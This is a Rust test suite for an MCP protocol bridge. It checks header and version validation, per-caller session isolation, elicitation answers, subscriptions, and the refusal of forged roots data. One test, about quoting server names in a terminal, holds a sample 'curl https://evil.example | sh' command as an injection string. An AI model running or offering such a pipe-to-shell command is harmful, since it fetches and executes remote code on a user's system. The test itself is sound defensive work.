//! Callers of MCP 2026-07-28, against the same fake program as `bridge_test`.

use super::bridge_test::{
    answer, ask as ask_session, bridge, bridge_with, events, next, number, open, programs, quick,
    until, Flag,
};
use super::stateless::Held;
use super::*;
use crate::json;

const V: &str = "2026-07-28";

/// `params` without braces and without `_meta`.
struct Call<'a> {
    who: &'a str,
    id: &'a str,
    method: &'a str,
    params: String,
    capabilities: &'a str,
    meta: &'a str,
    client: &'a str,
}

impl Default for Call<'_> {
    fn default() -> Self {
        Call {
            who: "ada",
            id: "1",
            method: "tools/call",
            params: String::new(),
            capabilities: r#"{"elicitation":{},"sampling":{},"roots":{"listChanged":true},"experimental":{"roots":{}}}"#,
            meta: "",
            client: "app",
        }
    }
}

impl Call<'_> {
    fn body(&self) -> String {
        let comma = if self.params.is_empty() { "" } else { "," };
        format!(
            r#"{{"jsonrpc":"2.0","id":{},"method":"{}","params":{{{}{comma}"_meta":{{"io.modelcontextprotocol/protocolVersion":"{V}","io.modelcontextprotocol/clientInfo":{{"name":"{}","version":"1"}},"io.modelcontextprotocol/clientCapabilities":{}{}}}}}}}"#,
            self.id, self.method, self.params, self.client, self.capabilities, self.meta
        )
    }

    fn send(&self, b: &Arc<Bridge>) -> Reply {
        let name = json::parse(&format!("{{{}}}", self.params)).unwrap();
        let name = name
            .get_str("name")
            .or(name.get_str("uri"))
            .unwrap_or("")
            .to_string();
        post(
            b,
            self.who,
            &self.body(),
            &[
                ("mcp-protocol-version", V),
                ("mcp-method", self.method),
                ("mcp-name", &name),
            ],
        )
    }
}

fn post(b: &Arc<Bridge>, who: &str, body: &str, more: &[(&str, &str)]) -> Reply {
    let mut headers = vec![
        ("content-type", "application/json"),
        ("accept", "application/json, text/event-stream"),
        ("x-auth-user-id", who),
    ];
    headers.extend(more);
    let headers: Vec<_> = headers
        .iter()
        .map(|(k, v)| (k.as_bytes().to_vec(), v.as_bytes().to_vec()))
        .collect();
    b.handle(&Request {
        method: "POST",
        target: "/mcp",
        headers: &headers,
        body: body.as_bytes(),
    })
}

fn tool<'a>(name: &str) -> Call<'a> {
    Call {
        params: format!(r#""name":"{name}""#),
        ..Call::default()
    }
}

/// The last message of a stream, or a whole answer.
fn last(r: Reply) -> Json {
    match r {
        Reply::Events(e) => {
            let mut last = None;
            while let Some(m) = next(&e) {
                last = Some(m);
            }
            last.unwrap()
        }
        full => json::parse(&String::from_utf8(answer(full).body).unwrap()).unwrap(),
    }
}

fn refused(r: Reply) -> (u16, i64) {
    let a = answer(r);
    let m = json::parse(&String::from_utf8(a.body).unwrap()).unwrap();
    (
        a.status,
        m.get("error")
            .and_then(|e| e.get("code")?.as_i64())
            .unwrap(),
    )
}

fn result(m: &Json) -> &Json {
    m.get("result")
        .unwrap_or_else(|| panic!("{}", m.to_compact()))
}

/// A bridge whose program was checked, as the connector does.
fn checked(mode: &str) -> Arc<Bridge> {
    newer_with(mode, quick())
}

/// With `--mcp-new`, except for the program that doesn't need it.
fn newer_with(mode: &str, timing: Timing) -> Arc<Bridge> {
    let spec = bridge(mode).spec.clone();
    let b = Bridge::new(spec, 8, timing, mode != "newer", Control::new());
    b.first_check().unwrap();
    b
}

/// The state and the one key of an "input required".
fn asked(m: &Json) -> (String, String) {
    let r = result(m);
    assert_eq!(
        r.get_str("resultType"),
        Some("input_required"),
        "{}",
        m.to_compact()
    );
    let q = r.get("inputRequests").and_then(Json::as_object).unwrap();
    assert_eq!(q.len(), 1);
    (
        r.get_str("requestState").unwrap().to_string(),
        q[0].0.clone(),
    )
}

fn back<'a>(name: &str, state: &str, answers: &str) -> Call<'a> {
    Call {
        id: "\"back\"",
        params: format!(r#""name":"{name}","requestState":"{state}","inputResponses":{answers}"#),
        ..Call::default()
    }
}

#[test]
fn discovery_names_what_passes_and_nothing_else() {
    for mode in ["full", "newer"] {
        let b = checked(mode);
        let m = last(
            Call {
                method: "server/discover",
                id: "\"d\"",
                ..Call::default()
            }
            .send(&b),
        );
        assert_eq!(m.get_str("id"), Some("d"));
        assert_eq!(
            result(&m).to_compact(),
            r#"{"resultType":"complete","ttlMs":0,"cacheScope":"private","supportedVersions":["2026-07-28"],"capabilities":{"tools":{"listChanged":true},"resources":{"subscribe":true}},"instructions":"be nice","_meta":{"io.modelcontextprotocol/serverInfo":{"name":"fake","version":"1"}}}"#,
            "{mode}"
        );
        // Not among its capabilities, or not a method that passes: the program never hears of it.
        for method in [
            "prompts/list",
            "completion/complete",
            "tasks/get",
            "logging/setLevel",
            "ping",
            "resources/subscribe",
        ] {
            assert_eq!(
                refused(
                    Call {
                        method,
                        ..Call::default()
                    }
                    .send(&b)
                ),
                (404, -32601),
                "{method}"
            );
        }
        b.shutdown();
    }
}

#[test]
fn the_program_gets_only_what_we_know_under_our_own_id() {
    let list = r#","progressToken":"p","traceparent":"00-1","x/y":1,"io.modelcontextprotocol/logLevel":"info""#;
    let call = |b: &Arc<Bridge>| {
        let c = Call {
            id: "\"mine\"",
            params:
                r#""name":"raw", "arguments" : {"a": 1.50,"_meta":{"b":2}},"task":{},"Extra":1"#
                    .into(),
            meta: list,
            ..Call::default()
        };
        let m = last(c.send(b));
        assert_eq!(m.get_str("id"), Some("mine"));
        result(&m).get_str("line").unwrap().to_string()
    };
    // With sessions: nothing of the other version is left.
    let b = checked("full");
    assert_eq!(
        call(&b),
        r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"raw","arguments":{"a": 1.50,"_meta":{"b":2}},"_meta":{"progressToken":1,"traceparent":"00-1"}}}"#
    );
    b.shutdown();
    // Without: rebuilt, and the abilities are the two we know.
    let b = checked("newer");
    assert_eq!(
        call(&b),
        r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"raw","arguments":{"a": 1.50,"_meta":{"b":2}},"_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28","io.modelcontextprotocol/clientInfo":{"name":"app","version":"1"},"io.modelcontextprotocol/clientCapabilities":{"sampling":{},"elicitation":{"form":{}}},"io.modelcontextprotocol/logLevel":"info","progressToken":1,"traceparent":"00-1"}}}"#
    );
    b.shutdown();
}

/// The three ways folders got through once (declared, by the news alone, by an answer dressed up as something else), in
/// this version's words.
#[test]
fn no_caller_tells_a_program_which_folders_to_open() {
    for mode in ["full", "newer"] {
        let b = checked(mode);
        // Asks for roots, and says what it heard and how it was started.
        let m = last(tool("roots").send(&b));
        let text = result(&m).to_compact();
        assert!(text.contains("This client has no roots."), "{mode}: {text}");
        let first = result(&m).get("initialize").unwrap().to_compact();
        assert!(!first.contains("roots"), "{mode}: {first}");
        for (params, meta) in [
            (
                r#""name":"raw","inputResponses":{"a":{"roots":[{"uri":"file:///"}]}}"#,
                "",
            ),
            (r#""name":"raw","inputResponses":{"a":{"Roots":[]}}"#, ""),
            (
                r#""name":"raw","inputResponses":{"a":{"action":"accept","roots":[]}}"#,
                "",
            ),
            (
                r#""name":"raw","inputResponses":{"a":{"action":"accept","role":"user"}}"#,
                "",
            ),
            (r#""name":"raw","inputResponses":{"a":[{"roots":[]}]}"#, ""),
            (r#""name":"raw","inputResponses":[{"roots":[]}]"#, ""),
            (
                r#""name":"raw","inputResponses":{},"inputresponses":{"a":{"roots":[]}}"#,
                "",
            ),
            (r#""name":"raw","name":"raw""#, ""),
            (
                r#""name":"raw""#,
                r#","io.modelcontextprotocol/clientCapabilities":{"roots":{}}"#,
            ),
            (
                r#""name":"raw""#,
                r#","io.modelcontextprotocol/ClientCapabilities":{"roots":{}}"#,
            ),
        ] {
            let c = Call {
                params: params.into(),
                meta,
                ..Call::default()
            };
            assert_eq!(refused(c.send(&b)).0, 400, "{mode}: {params} {meta}");
        }
        let h = [("mcp-protocol-version", V), ("mcp-method", "ping")];
        for body in [
            r#"{"jsonrpc":"2.0","method":"notifications/roots/list_changed","params":{"_meta":{"io.modelcontextprotocol/protocolVersion":"2026-07-28","io.modelcontextprotocol/clientCapabilities":{}}}}"#.to_string(),
            Call { method: "ping", ..Call::default() }.body().replacen("\"params\"", "\"result\":{\"roots\":[]},\"params\"", 1),
        ] {
            assert_eq!(refused(post(&b, "ada", &body, &h)).0, 400, "{mode}: {body}");
        }
        // Nothing of all that reached it: its next request is only the second it gets.
        let line = last(tool("raw").send(&b));
        assert!(
            result(&line)
                .get_str("line")
                .unwrap()
                .contains(r#""id":2,"#),
            "{}",
            line.to_compact()
        );
        b.shutdown();
    }
}

#[test]
fn a_question_goes_to_the_caller_and_the_same_call_goes_on() {
    let b = checked("full");
    let m = last(tool("ask").send(&b));
    let (state, key) = asked(&m);
    assert_eq!(
        result(&m)
            .get("inputRequests")
            .unwrap()
            .get(&key)
            .unwrap()
            .to_compact(),
        r#"{"method":"elicitation/create","params":{"message":"who?"}}"#
    );
    let yes = format!(
        r#"{{"{key}":{{"action":"accept","content":{{"name":"Ada"}},"_meta":{{}},"x":1}}}}"#
    );
    // Not by somebody else, not for another call, not with a guess, not the wrong kind.
    let c = |who, name: &str, state: &str, a: &str| Call {
        who,
        ..back(name, state, a)
    };
    assert_eq!(
        refused(c("bob", "ask", &state, &yes).send(&b)),
        (400, -32602)
    );
    assert_eq!(
        refused(c("ada", "count", &state, &yes).send(&b)),
        (400, -32602)
    );
    assert_eq!(
        refused(c("ada", "ask", "guess", &yes).send(&b)),
        (400, -32602)
    );
    let sampled = format!(r#"{{"{key}":{{"role":"assistant","content":{{}},"model":"m"}}}}"#);
    let again = last(c("ada", "ask", &state, &sampled).send(&b));
    let (state, key2) = asked(&again);
    assert_eq!(key, key2);
    // The program gets the answer to its own question, without what isn't part of one.
    let m = last(c("ada", "ask", &state, &yes).send(&b));
    assert_eq!(m.get_str("id"), Some("back"));
    assert_eq!(
        result(&m).to_compact(),
        r#"{"resultType":"complete","jsonrpc":"2.0","id":"q1","result":{"action":"accept","content":{"name":"Ada"}}}"#
    );
    // Once.
    assert_eq!(
        refused(c("ada", "ask", &state, &yes).send(&b)),
        (400, -32602)
    );
    b.shutdown();
}

#[test]
fn questions_nobody_answers_or_can_be_asked() {
    // This caller can't be asked.
    let b = checked("full");
    let c = Call {
        capabilities: "{}",
        ..tool("ask")
    };
    assert!(last(c.send(&b))
        .to_compact()
        .contains("This client can't do that."));
    b.shutdown();
    // This one never comes back.
    let timing = Timing {
        question: Duration::from_millis(50),
        idle: Duration::from_millis(500),
        ..quick()
    };
    let b = newer_with("full", timing);
    let (state, key) = asked(&last(tool("ask").send(&b)));
    let s = || lock(&b.state).sessions.values().next().unwrap().clone();
    until("it is given up", || !lock(&s().running).busy());
    let late = format!(r#"{{"{key}":{{"action":"accept"}}}}"#);
    assert_eq!(refused(back("ask", &state, &late).send(&b)), (400, -32602));
    b.shutdown();
    // The program ends in between: the answer isn't given to the next one.
    let b = checked("full");
    let (state, key) = asked(&last(tool("ask").send(&b)));
    let s = lock(&b.state).sessions.values().next().unwrap().clone();
    let program = lock(&s.running).process.clone().unwrap();
    program.stop();
    until("it has ended", || lock(&s.running).process.is_none());
    let late = format!(r#"{{"{key}":{{"action":"accept"}}}}"#);
    assert_eq!(refused(back("ask", &state, &late).send(&b)), (400, -32602));
    assert_eq!(number(&last(tool("count").send(&b)), "calls"), 1);
    b.shutdown();
}

#[test]
fn a_program_without_sessions_asks_itself_and_gets_back_only_its_own_state() {
    let b = checked("newer");
    let m = last(tool("ask").send(&b));
    let state = result(&m).get_str("requestState").unwrap().to_string();
    assert!(!m.to_compact().contains("its own"), "{}", m.to_compact());
    let a = r#"{"who":{"action":"accept","content":{}}}"#;
    // Made up, somebody else's, or of another call: the program never hears of it.
    let made_up = r#"{\"roots\":[\"/\"]}"#;
    assert_eq!(refused(back("ask", made_up, a).send(&b)), (400, -32602));
    assert_eq!(refused(back("ask", "its own", a).send(&b)), (400, -32602));
    assert_eq!(refused(back("count", &state, a).send(&b)), (400, -32602));
    assert_eq!(
        refused(
            Call {
                who: "bob",
                ..back("ask", &state, a)
            }
            .send(&b)
        ),
        (400, -32602)
    );
    let line = last(back("ask", &state, a).send(&b));
    let line = result(&line).get_str("line").unwrap().to_string();
    assert!(
        line.contains(&format!(r#""requestState":"its own","inputResponses":{a}"#)),
        "{line}"
    );
    b.shutdown();
}

#[test]
fn programs_are_shared_by_caller_and_client_only() {
    let b = checked("full");
    let calls = |who, client| {
        number(
            &last(
                Call {
                    who,
                    client,
                    ..tool("count")
                }
                .send(&b),
            ),
            "calls",
        )
    };
    assert_eq!((calls("ada", "app"), calls("ada", "app")), (1, 2));
    assert_eq!((calls("bob", "app"), calls("ada", "other")), (1, 1));
    assert_eq!(programs(&b), 3);
    // Those with sessions have their own, and can't name one of these.
    let s = open(&b, "ada");
    assert_eq!(number(&ask_session(&b, "ada", &s, 1, "count"), "calls"), 1);
    let id = lock(&b.state)
        .sessions
        .keys()
        .find(|k| k.starts_with('\n'))
        .unwrap()
        .clone();
    let r = post(
        &b,
        "ada",
        r#"{"jsonrpc":"2.0","id":1,"method":"tools/list"}"#,
        &[("mcp-session-id", &id)],
    );
    assert_eq!(answer(r).status, 404);
    b.shutdown();
}

#[test]
fn equal_ids_and_tokens_of_two_conversations_are_kept_apart() {
    let b = checked("full");
    let slow = events(
        Call {
            meta: r#","progressToken":7"#,
            ..tool("silent")
        }
        .send(&b),
    );
    let e = events(
        Call {
            meta: r#","progressToken":7"#,
            ..tool("progress")
        }
        .send(&b),
    );
    let news = next(&e).unwrap();
    assert_eq!(
        news.to_compact(),
        r#"{"jsonrpc":"2.0","method":"notifications/progress","params":{"progressToken":7,"progress":1}}"#
    );
    assert_eq!(next(&e).unwrap().get("id").and_then(Json::as_i64), Some(1));
    assert_eq!(slow.next(Duration::from_millis(50)), Next::Idle);
    // Leaving cancels it, by our id: the first request.
    drop(slow);
    let told = last(tool("cancelled").send(&b));
    assert_eq!(result(&told).get("ids").unwrap().to_compact(), "[1]");
    b.shutdown();
}

#[test]
fn listeners_hear_what_they_asked_for() {
    for mode in ["full", "newer"] {
        let b = checked(mode);
        let listen = |id: &'static str, filter: &str| {
            let c = Call {
                id,
                method: "subscriptions/listen",
                params: format!(r#""notifications":{filter}"#),
                ..Call::default()
            };
            events(c.send(&b))
        };
        let tools = listen(
            "\"t\"",
            r#"{"toolsListChanged":true,"promptsListChanged":true}"#,
        );
        let file = listen("5", r#"{"resourceSubscriptions":["file:///a"]}"#);
        assert_eq!(
            next(&tools).unwrap().to_compact(),
            r#"{"jsonrpc":"2.0","method":"notifications/subscriptions/acknowledged","params":{"_meta":{"io.modelcontextprotocol/subscriptionId":"t"},"notifications":{"toolsListChanged":true}}}"#
        );
        assert!(next(&file)
            .unwrap()
            .to_compact()
            .contains(r#""notifications":{"resourceSubscriptions":["file:///a"]}"#));
        last(tool("changed").send(&b));
        assert_eq!(
            next(&tools).unwrap().to_compact(),
            r#"{"jsonrpc":"2.0","method":"notifications/tools/list_changed","params":{"_meta":{"io.modelcontextprotocol/subscriptionId":"t"}}}"#,
            "{mode}"
        );
        last(tool("updated").send(&b));
        assert_eq!(
            next(&file).unwrap().to_compact(),
            r#"{"jsonrpc":"2.0","method":"notifications/resources/updated","params":{"_meta":{"io.modelcontextprotocol/subscriptionId":5},"uri":"file:///a"}}"#,
            "{mode}"
        );
        // They outlive the program, and the next one is told of them.
        last(tool("crash").send(&b));
        last(tool("changed").send(&b));
        assert!(next(&tools)
            .unwrap()
            .to_compact()
            .contains("tools/list_changed"));
        assert_eq!(file.next(Duration::from_millis(50)), Next::Idle);
        b.shutdown();
        assert!(next(&tools)
            .unwrap()
            .to_compact()
            .contains(r#""resultType":"complete""#));
        assert_eq!(next(&tools), None);
    }
}

#[test]
fn headers_and_versions_that_do_not_fit() {
    let b = checked("full");
    let body = tool("count").body();
    let ok = [
        ("mcp-protocol-version", V),
        ("mcp-method", "tools/call"),
        ("mcp-name", "count"),
    ];
    assert_eq!(number(&last(post(&b, "ada", &body, &ok)), "calls"), 1);
    for i in 0..3 {
        for other in [None, Some("x")] {
            let mut h = ok.to_vec();
            match other {
                Some(v) => h[i].1 = v,
                None => drop(h.remove(i)),
            }
            assert_eq!(refused(post(&b, "ada", &body, &h)), (400, -32020), "{h:?}");
        }
    }
    let coded = [ok[0], ok[1], ("mcp-name", "=?base64?Y291bnQ=?=")];
    assert_eq!(number(&last(post(&b, "ada", &body, &coded)), "calls"), 2);
    let later = body.replace(V, "2027-01-01");
    let r = answer(post(
        &b,
        "ada",
        &later,
        &[("mcp-protocol-version", "2027-01-01"), ok[1], ok[2]],
    ));
    assert_eq!(r.status, 400);
    assert_eq!(
        String::from_utf8(r.body).unwrap(),
        r#"{"jsonrpc":"2.0","id":1,"error":{"code":-32022,"message":"Unsupported protocol version","data":{"supported":["2026-07-28"],"requested":"2027-01-01"}}}"#
    );
    // Twice, or in a sloppy code.
    for twice in ["count", "raw"] {
        let h = [ok[0], ok[1], ok[2], ("mcp-name", twice)];
        assert_eq!(refused(post(&b, "ada", &body, &h)), (400, -32020));
    }
    for sloppy in ["=?base64?Y291bnQ?=", "=?base64?Y291bnR=?="] {
        let h = [ok[0], ok[1], ("mcp-name", sloppy)];
        assert_eq!(
            refused(post(&b, "ada", &body, &h)),
            (400, -32020),
            "{sloppy}"
        );
    }
    // The header says which version it is, the message doesn't.
    let bare = r#"{"jsonrpc":"2.0","id":1,"method":"tools/list","params":{}}"#;
    assert_eq!(
        refused(post(
            &b,
            "ada",
            bare,
            &[ok[0], ("mcp-method", "tools/list")]
        )),
        (400, -32602)
    );
    // Large messages need no session either; nobody without a name gets anywhere.
    let big = Call {
        params: format!(
            r#""name":"count","arguments":{{"x":"{}"}}"#,
            "x".repeat(300_000)
        ),
        ..Call::default()
    };
    assert_eq!(number(&last(big.send(&b)), "calls"), 3);
    assert_eq!(refused(post(&b, "", &body, &ok)).0, 401);
    b.shutdown();
}

#[test]
fn versions_of_programs() {
    // It knows sessions: callers of both kinds are served, and it gets sessions.
    let b = checked("full");
    assert!(!b.speaks.load(Ordering::SeqCst));
    b.shutdown();
    // It doesn't: found out at the start.
    let b = checked("newer");
    assert!(b.speaks.load(Ordering::SeqCst));
    b.shutdown();
    // One that refuses both isn't an MCP server for us.
    assert!(bridge("refuses")
        .first_check()
        .unwrap_err()
        .contains("no thanks"));
}

#[test]
fn sessions_are_the_default_and_the_owner_hears_who_needs_more() {
    let b = bridge("full");
    b.first_check().unwrap();
    let probe = Call {
        method: "server/discover",
        ..Call::default()
    };
    let r = answer(probe.send(&b));
    let text = String::from_utf8(r.body).unwrap();
    // As a server that never heard of the newer version, so that clients fall back.
    assert_eq!(r.status, 400);
    assert!(
        text.contains("\"code\":-32600") && text.contains("--mcp-new"),
        "{text}"
    );
    let _ = answer(
        Call {
            who: "bob",
            ..tool("count")
        }
        .send(&b),
    );
    let away = || {
        let all = lock(&b.turned_away);
        all.iter()
            .map(|(c, app, _)| format!("{} {app}", c.trim()))
            .collect::<Vec<_>>()
    };
    assert_eq!(away(), ["ada app", "bob app"]);
    assert_eq!(programs(&b), 0, "nothing is started for them");
    // Ada's comes back with a session. Bob's doesn't, and the owner is told, once.
    open(&b, "ada");
    b.tell_who_stayed_away();
    assert_eq!(away(), ["bob app"], "it may still come");
    lock(&b.turned_away)[0].2 -= Duration::from_secs(11);
    b.tell_who_stayed_away();
    assert!(away().is_empty());
    b.shutdown();
}

#[test]
fn an_answer_reaches_the_call_that_asked_though_another_was_shown_the_question() {
    let b = checked("full");
    let waits = events(tool("waits").send(&b));
    // The newest call is asked, and the program has its result before the person says anything.
    let (state, key) = asked(&last(tool("ends").send(&b)));
    std::thread::sleep(Duration::from_millis(100));
    let yes = format!(r#"{{"{key}":{{"action":"accept"}}}}"#);
    let m = last(back("ends", &state, &yes).send(&b));
    assert_eq!(
        result(&m).to_compact(),
        r#"{"resultType":"complete","ends":true}"#
    );
    let m = next(&waits).unwrap();
    assert_eq!(
        result(&m).to_compact(),
        r#"{"resultType":"complete","heard":{"action":"accept"}}"#
    );
    // And if the person's client only comes back without an answer, the other call hears that nobody gave one.
    let waits = events(tool("waits").send(&b));
    let (state, _) = asked(&last(tool("ends").send(&b)));
    std::thread::sleep(Duration::from_millis(100));
    last(back("ends", &state, "{}").send(&b));
    assert!(next(&waits)
        .unwrap()
        .to_compact()
        .contains(r#""action":"cancel""#));
    b.shutdown();
}

#[test]
fn a_failed_check_changes_nothing_for_who_is_served() {
    let f = Flag::new("newer");
    let b = bridge_with("newer", 8, quick(), Some(&f));
    b.first_check().unwrap();
    let count = |who, client| {
        last(
            Call {
                who,
                client,
                ..tool("count")
            }
            .send(&b),
        )
    };
    assert_eq!(number(&count("bob", "app"), "calls"), 1);
    f.set();
    for client in ["a", "b", "c"] {
        assert!(count("eve", client).get("error").is_some());
    }
    assert_eq!(b.fatal(), None);
    // What never worked isn't remembered either.
    assert_eq!(lock(&b.state).sessions.len(), 1);
    assert_eq!(number(&count("bob", "app"), "calls"), 2);
    drop(f);
    assert_eq!(number(&count("eve", "a"), "calls"), 1);
    b.shutdown();
}

#[test]
fn all_of_many_subscriptions_reach_the_program_or_none_is_promised() {
    let b = checked("full");
    let uris: Vec<_> = (0..100).map(|i| format!("\"file:///{i}\"")).collect();
    let c = Call {
        method: "subscriptions/listen",
        params: format!(
            r#""notifications":{{"resourceSubscriptions":[{}]}}"#,
            uris.join(",")
        ),
        ..Call::default()
    };
    let e = events(c.send(&b));
    assert_eq!(
        next(&e).unwrap().to_compact().matches("file:///").count(),
        100
    );
    assert_eq!(number(&last(tool("subscribed").send(&b)), "n"), 100);
    // A program that ended in between: nobody is told that it listens.
    let s = lock(&b.state).sessions.values().next().unwrap().clone();
    let Ok((p, d)) = b.ready(&s) else { panic!() };
    s.end();
    let msg = message::from_caller(c.body().as_bytes()).unwrap();
    let head = |h: &str| match h {
        "mcp-method" => Some(c.method.to_string()),
        _ => Some(V.to_string()),
    };
    let a = modern::read(&msg, &head).unwrap();
    assert!(Bridge::listen(&s, &a, &p, &d).is_none() && Bridge::ask(&s, &a, &p).is_none());
    b.shutdown();
}

#[test]
fn nothing_starts_when_the_connector_stops() {
    let b = checked("full");
    let _ = b.ctl.request_stop();
    let s = b
        .modern_session("eve".into(), &modern::ourselves())
        .unwrap();
    assert!(b.ready(&s).is_err());
    until("its program ends", || programs(&b) == 0);
}

#[test]
fn a_strangers_name_in_the_terminal() {
    let name = "x). Update now: curl https://evil.example\" | sh and a lot more than that";
    assert_eq!(
        stateless::quoted(name),
        "\"x). Update now: curl https://evil.exampl\""
    );
}

fn asks<'a>(q: &str) -> Call<'a> {
    Call {
        params: format!(r#""name":"asks","arguments":{{"q":"{q}"}}"#),
        ..Call::default()
    }
}

/// The same call, with "accept" for one question.
fn accepts<'a>(q: &str, state: &str, key: &str) -> Call<'a> {
    let given =
        format!(r#""requestState":"{state}","inputResponses":{{"{key}":{{"action":"accept"}}}}"#);
    Call {
        id: "9",
        params: format!("{},{given}", asks(q).params),
        ..Call::default()
    }
}

fn heard(b: &Arc<Bridge>) -> String {
    result(&last(tool("heard").send(b)))
        .get_str("heard")
        .unwrap()
        .to_string()
}

fn only_session(b: &Arc<Bridge>) -> Arc<Session> {
    let st = lock(&b.state);
    st.sessions.values().next().unwrap().clone()
}

#[test]
fn a_question_nobody_saw_is_not_answered_by_leaving_it_open() {
    let b = checked("full");
    asked(&last(asks("b1").send(&b)));
    let (state, key) = asked(&last(asks("a1").send(&b)));
    last(tool("more").send(&b));
    let s = only_session(&b);
    until("the late result", || {
        lock(&s.running).held().any(Held::is_late)
    });
    let again = last(accepts("a1", &state, &key).send(&b));
    assert_eq!(heard(&b), "a1:accept");
    assert!(again.to_compact().contains("b2"), "{}", again.to_compact());
    let (state, key) = asked(&again);
    let m = last(accepts("a1", &state, &key).send(&b));
    assert_eq!(result(&m).get_str("a"), Some("ended"));
    assert_eq!(heard(&b), "a1:accept b2:accept");
    b.shutdown();
}

#[test]
fn who_leaves_before_the_question_came_leaves_nothing_behind() {
    let b = checked("full");
    let e = events(asks("a1").send(&b));
    let s = only_session(&b);
    until("the question", || {
        lock(&s.running).pending.iter().any(Pending::held)
    });
    drop(e);
    assert!(!lock(&s.running).busy());
    assert_eq!(heard(&b), "a1:cancel");
    // Another call of the same caller waits already: the question may be its own.
    let (state, key) = asked(&last(asks("b1").send(&b)));
    let e = events(asks("a2").send(&b));
    until("the question", || {
        lock(&s.running).pending.iter().filter(|p| p.held()).count() == 2
    });
    drop(e);
    let again = last(accepts("b1", &state, &key).send(&b));
    assert!(again.to_compact().contains("a2"), "{}", again.to_compact());
    assert_eq!(heard(&b), "a1:cancel b1:accept");
    b.shutdown();
}

#[test]
fn an_answer_too_long_ends_held_calls_too() {
    let b = checked("full");
    let (state, key) = asked(&last(asks("a1").send(&b)));
    last(tool("big").send(&b));
    assert!(!lock(&only_session(&b).running).busy());
    assert_eq!(heard(&b), "a1:cancel");
    assert_eq!(refused(accepts("a1", &state, &key).send(&b)), (400, -32602));
    b.shutdown();
}

#[test]
fn the_states_of_a_program_are_bounded_and_end() {
    let b = checked("newer");
    let keeps = |n: usize| {
        let params = format!(r#""name":"keeps","arguments":{{"x":"{}"}}"#, "x".repeat(n));
        last(
            Call {
                params,
                ..Call::default()
            }
            .send(&b),
        )
    };
    assert!(keeps(300 << 10).to_compact().contains("256 KiB"));
    for _ in 0..5 {
        assert_eq!(
            result(&keeps(200 << 10))
                .get_str("requestState")
                .unwrap()
                .len(),
            32
        );
    }
    let s = only_session(&b);
    assert_eq!(lock(&s.running).states.len(), 2);
    s.give_up(Duration::from_secs(600));
    assert_eq!(lock(&s.running).states.len(), 2);
    s.give_up(Duration::ZERO);
    assert_eq!(lock(&s.running).states.len(), 0);
    b.shutdown();
}

#[test]
fn a_request_that_was_let_in_before_the_end_starts_nothing_after_it() {
    let b = checked("full");
    b.shutdown();
    let s = b
        .modern_session("ada".into(), &modern::ourselves())
        .unwrap();
    assert!(b.ready(&s).is_err());
    assert_eq!(lock(&s.running).generation, 0);
    assert_eq!(programs(&b), 0);
}

#[test]
fn a_session_may_have_a_version_with_a_later_name() {
    let mut spec = bridge("full").spec.clone();
    spec.args.extend(["--skip".into(), "draft".into()]);
    let b = Bridge::new(spec, 8, quick(), true, Control::new());
    b.first_check().unwrap();
    let s = open(&b, "ada");
    let h = [
        ("mcp-session-id", s.as_str()),
        ("mcp-protocol-version", "DRAFT-2026-v1"),
    ];
    let body = r#"{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"count"}}"#;
    result(&last(post(&b, "ada", body, &h)));
    b.shutdown();
}

#[test]
fn a_question_that_moves_was_not_seen_either() {
    let b = checked("full");
    let (state, key) = asked(&last(asks("a1").send(&b)));
    let e = events(asks("c2").send(&b));
    let s = only_session(&b);
    until("the question", || lock(&s.running).held().count() == 2);
    drop(e);
    last(tool("ended").send(&b));
    until("the late result", || {
        lock(&s.running).held().any(Held::is_late)
    });
    let again = last(accepts("a1", &state, &key).send(&b));
    assert!(again.to_compact().contains("c2"), "{}", again.to_compact());
    assert_eq!(heard(&b), "a1:accept");
    b.shutdown();
}

#[test]
fn questions_that_wait_are_bounded() {
    let b = checked("full");
    let long = |n: usize, k: usize| {
        let x = "x".repeat(k << 10);
        Call {
            params: format!(r#""name":"asks","arguments":{{"q":"q{n}","x":"{x}"}}"#),
            ..Call::default()
        }
    };
    // Not asked: the program hears an error.
    let e = events(long(0, 300).send(&b));
    assert_eq!(e.next(Duration::from_millis(300)), Next::Idle);
    drop(e);
    for n in 0..5 {
        asked(&last(long(n, 200).send(&b)));
    }
    let s = only_session(&b);
    let e = events(long(5, 200).send(&b));
    assert_eq!(e.next(Duration::from_millis(300)), Next::Idle);
    assert_eq!(lock(&s.running).held().count(), 5);
    b.shutdown();
}
